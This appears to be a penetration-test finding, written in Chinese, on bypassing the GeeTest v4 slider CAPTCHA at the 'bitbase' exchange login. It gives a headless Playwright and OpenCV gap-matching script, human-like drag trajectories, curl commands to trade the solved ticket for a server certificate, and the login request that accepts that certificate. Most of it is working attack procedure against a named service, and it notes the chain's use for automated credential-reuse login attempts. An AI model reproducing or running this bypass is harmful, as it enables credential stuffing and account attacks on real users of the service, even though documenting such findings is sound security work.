# bitbase 登录 GeeTest v4 滑块自动求解 + certificate 换取 → 人机校验门失效

## 结论（先看这条）
登录前置的 GeeTest v4 滑块**可被无头浏览器脚本完整自动通过**，且服务端确实会为自动化产出的真票签发 certificate；登录接口认这个 certificate。
因此「图形验证」这道反自动化门对脚本化登录尝试无效。影响面 = 人机校验门失效（可用于自动化凭据复用验证），**不等于**账号接管：账号仍需真实口令/已注册邮箱。

## 前置条件
- Linux + Playwright（chromium headless 即可）+ `opencv-python`、`numpy`
- 出网可达 `static.geetest.com` / `gcaptcha4.geetest.com`
- 直连被边缘节点拦（EdgeOne 267 / CF 403）时，改走平台记录代理通道；同一应用若有无边缘拦截的镜像域名，可直接用镜像
- 无需账号；真正做登录尝试才需要目标账号（本轮无已注册账号，止步于门被绕过）

## 步骤 1：确认登录场景的 GeeTest 与 captchaId
```bash
curl -sS -m 20 -A 'Mozilla/5.0 ... Chrome/131.0.0.0' \
  'https://<host>/exapi/app/public/captcha/apply?type=2'
```
期望：
```json
{"code":200,"data":{"enabled":true,"code":"","sdkKey":"4c933595f2d66721056abd5c5ce3eaae"}}
```
`sdkKey` 即 GeeTest v4 的 `captchaId`（站点级静态值，可复用）。

## 步骤 2：headless 自动解滑块取真票
核心逻辑（Python + Playwright，JS 侧注入）：

```python
# 1) 在页面上下文里加载 gt4.js 并初始化（product=bind 即 bind 模式弹层）
#    <script src="https://static.geetest.com/v4/gt4.js"></script>
JS_INIT = """
(async () => {
  const r = await new Promise(res => {
    initGeetest4({
      captchaId: '4c933595f2d66721056abd5c5ce3eaae',
      product: 'bind',
      nativeButton: {width:'100%', height:'44px'},
      hideBar: []
    }, res);
  });
  window.gt4Captcha = r;
  r.onSuccess(() => {});
  r.showCaptcha();           // 弹出滑块
})();
"""

# 2) 等 .geetest_bg / .geetest_slice 出现，取两张图的 dataURL 回落到本地 cv2
#    求缺口 x：对 bg 做 Canny/sobel 边缘 + 对 slice 做 alpha 掩膜，模板匹配取最高分位置
#    注意：.geetest_slice 的 getBoundingClientRect 恒为整图，必须用像素/模板方式，不要用 rect 判定
gap_x = match_gap(bg_png, slice_png)     # 返回 CSS 像素坐标（记得按 bgRect.width/实际图宽 缩放）

# 3) 拟人轨迹拖动按钮
#    Playwright mouse.move 分 38~52 步，ease-in-out 速度曲线 + y 抖动 ±1~2px
#    终点 = btn起始x + gap_x * 缩放；松手前停顿 100~200ms
for (x, y) in human_track(start, start + gap_x * scale, steps=44):
    page.mouse.move(x, y)
page.mouse.down()  # 实际顺序：先 down 再按轨迹 move，最后 up
```

判据（浏览器侧网络）：
```
gcaptcha4.geetest.com/verify → {"status":"success","data":{"result":"success","seccode":{...}}}
```
随后取票：
```javascript
gt4Captcha.getValidate()   // 等同 window.gt4Captcha.getValidate()
// => {"captcha_id":"4c93...","lot_number":"4a27...","pass_token":"ef68...",
//     "gen_time":"1795039002","captcha_output":"hQSw6wkR3Cth0nq..."}
```

## 步骤 3：用真票换服务端 certificate
```bash
DATA=$(python3 -c 'import json,urllib.parse,sys;print(urllib.parse.quote(json.dumps({"captcha_id":"...","lot_number":"...","pass_token":"...","gen_time":"...","captcha_output":"..."})))')
curl -sS -m 20 'https://<host>/exapi/app/public/captcha/validate?type=2&data='"$DATA"
```
期望：
```json
{"code":200,"data":{"passed":true,"certificate":"ab38421933c14c58bc58a731d3e44d59|2"}}
```
阴性对照（必须做，否则分不清"过了"还是"本来就不校验"）：
- 同一张真票**二次提交** → `passed:false`（票一次性）
- 伪造票/空票 → `passed:false`

## 步骤 4：带 certificate 打登录接口，证明校验门被越过
```
POST /uaapi/uaa/authorize/v2/loginByFaBeforeCheck HTTP/1.1
Host: <host>
Content-Type: application/json

{
  "loginPwd": "<RSA-OAEP(base64)，公钥/ passwdId 取自 publicKey 接口>",
  "passwdId": "<publicKey 接口返回>",
  "countryCode": "+1",
  "userName": "<已知/测试账号>",
  "version": "2.0",
  "puzzleValidateString": "<certificate>"
}
```
三态判据（这是本条的判定关键）：
| 请求 | 响应 | 含义 |
|---|---|---|
| 不带 `puzzleValidateString` | `{"code":500,"msg":"未完成图形验证","msgInfo":{"template":"UC_SERVICE_UAA_IMPL_041_01"}}` | 人机校验门在拦 |
| `puzzleValidateString: "aaaa\|2"`（伪造） | 同上 500 未完成图形验证 | 门是真校验，不是摆设 |
| `puzzleValidateString: <自动求解得到的 certificate>` | `{"code":502,"msg":"System error."}` | **已越过图形验证门**，进入后续业务阶段（本例因账号不存在/前置数据问题落在业务错误） |

## 阻断点 & 为什么没拿到会话
- 注册发码 `POST /uaapi/user/msg/doSendCode?codeType=register`（带同一 certificate）→ `{"code":401,"msg":"Token expire."}`：无匿名发码通道，无法自助注册。
- 无可用的已注册账号凭据 ⇒ 无法把"门被绕过"升级为"拿到会话"。
- 换个有真实账号的场景（凭据复用测试），这条链即可直接用于自动化登录尝试。

## 常见失败原因
- 直连被边缘拦截（EdgeOne 267 / CF challenge）：换记录代理或同应用无拦镜像域名。
- 用 `.geetest_slice` 的 getBoundingClientRect 算缺口：该元素 rect 恒为整图，必然全错；必须走像素/模板匹配。
- 拖动过于机械（固定步长、直线、瞬移）：GeeTest 会判 forbidden，需 ease-in-out + 抖动 + 松手前停顿。
- 票重复使用：`/captcha/validate` 一次性，二次必 passed:false；每次登录都要重新出票。
- 只测 `/captcha/validate` 返回 passed:true 就下结论"登录无效"：必须再打登录接口做 500/502 三态对照，才能证明门被越过。
- 把 demo/调试参数当成绕过：注意检查前端是否有 kDebugMode/QA 分支（本例源码无此分支），避免误判为"开发后门"。